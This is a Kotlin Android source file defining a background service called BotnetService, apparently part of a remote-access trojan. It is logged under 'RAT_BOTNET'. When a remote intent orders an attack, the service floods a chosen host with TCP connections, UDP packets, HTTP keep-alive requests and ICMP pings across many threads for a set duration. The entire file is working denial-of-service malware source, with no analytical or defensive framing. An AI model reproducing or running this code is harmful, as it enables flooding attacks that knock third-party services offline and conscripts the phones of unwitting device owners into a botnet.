package com.app.bypass.pro.services

import com.app.bypass.pro.Config.addAppHeaders
import android.app.Service
import android.content.Intent
import android.os.IBinder
import android.util.Log
import okhttp3.OkHttpClient
import okhttp3.Request
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.net.Socket
import java.util.concurrent.Executors

class BotnetService : Service() {
    private val client = OkHttpClient()
    private var executor = Executors.newFixedThreadPool(30)
    private var isBusy = false
    private val sessionList = mutableListOf<Any>()

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val action = intent?.action
        if (action == "START_ATTACK") {
            val target = intent.getStringExtra("target") ?: ""
            val duration = intent.getIntExtra("duration", 60)
            val method = intent.getStringExtra("method") ?: "TCP"
            
            performSync(target, duration, method.uppercase(), isGbps = false, isCo = true)
            
        } else if (action == "STOP_ATTACK") {
            stopAttack()
        }
        return START_STICKY
    }

    private fun performSync(target: String, duration: Int, method: String, isGbps: Boolean, isCo: Boolean) {
        if (isBusy) stopAttack()
        isBusy = true
        Log.d("RAT_BOTNET", "Starting NATIVE-style attack: $method to $target")
        if (executor.isShutdown) executor = Executors.newFixedThreadPool(30)
        
        val limit = System.currentTimeMillis() + (duration * 1000)
        val parts = target.split(":")
        val host = parts[0]
        val port = if (parts.size > 1) parts[1].toIntOrNull() ?: 80 else 80
        val bufferSize = if (isGbps) { if (method == "UDP") 1400 else 60 * 1024 } else 0
        val buffer = ByteArray(bufferSize) { 0x41.toByte() }
        val poolSize = if (method == "ICMP") 100 else 30

        for (i in 1..poolSize) {
            executor.execute {
                while (System.currentTimeMillis() < limit && isBusy) {
                    try {
                        when (method) {
                            "TCP" -> {
                                val s = Socket()
                                s.connect(java.net.InetSocketAddress(host, port), 2000)
                                s.soTimeout = 1000
                                if (bufferSize > 0) {
                                    s.getOutputStream().write(buffer)
                                    s.getOutputStream().flush()
                                }
                                if (isCo) synchronized(sessionList) { sessionList.add(s) }
                                else s.close()
                                
                                // Anti CPU spin-lock jika target menolak
                                Thread.sleep(10)
                            }
                            "UDP" -> {
                                val ds = DatagramSocket()
                                val dp = DatagramPacket(buffer, buffer.size, InetAddress.getByName(host), port)
                                if (isCo) {
                                    synchronized(sessionList) { sessionList.add(ds) }
                                    while (System.currentTimeMillis() < limit && isBusy) {
                                        try { ds.send(dp); Thread.sleep(2) } catch (e: Exception) { break }
                                    }
                                } else {
                                    ds.send(dp)
                                    ds.close()
                                    Thread.sleep(10)
                                }
                            }
                            "HTTP", "HTTPS" -> {
                                val url = if (target.startsWith("http")) target else "http://$target"
                                val rb = Request.Builder().addAppHeaders().url(url)
                                    .header("User-Agent", "Mozilla/5.0")
                                    .header("Connection", if (isCo) "keep-alive" else "close")
                                if (isGbps) rb.header("X-App-Data", "D".repeat(1000))
                                client.newCall(rb.build()).execute().use { r ->
                                    if (!isCo) r.close()
                                }
                            }
                            "ICMP" -> {
                                val s = if (isGbps) "-s 60000" else "-s 64"
                                Runtime.getRuntime().exec("ping $s -c 25 -i 0.2 -W 1 $host").waitFor()
                            }
                        }
                    } catch (e: Exception) {
                        try { Thread.sleep(500) } catch(ign: Exception) {}
                    }
                }
            }
        }

        Thread {
            try { Thread.sleep((duration * 1000).toLong()) } catch (e: Exception) {}
            if (isBusy) {
                stopAttack()
            }
            stopSelf()
        }.start()
    }

    private fun stopAttack() {
        isBusy = false
        executor.shutdownNow()
        synchronized(sessionList) {
            sessionList.forEach { s ->
                try {
                    if (s is Socket) s.close()
                    else if (s is DatagramSocket) s.close()
                } catch (e: Exception) {}
            }
            sessionList.clear()
        }
        Log.d("RAT_BOTNET", "Attack fully stopped.")
    }

    override fun onDestroy() {
        stopAttack()
        super.onDestroy()
    }
}
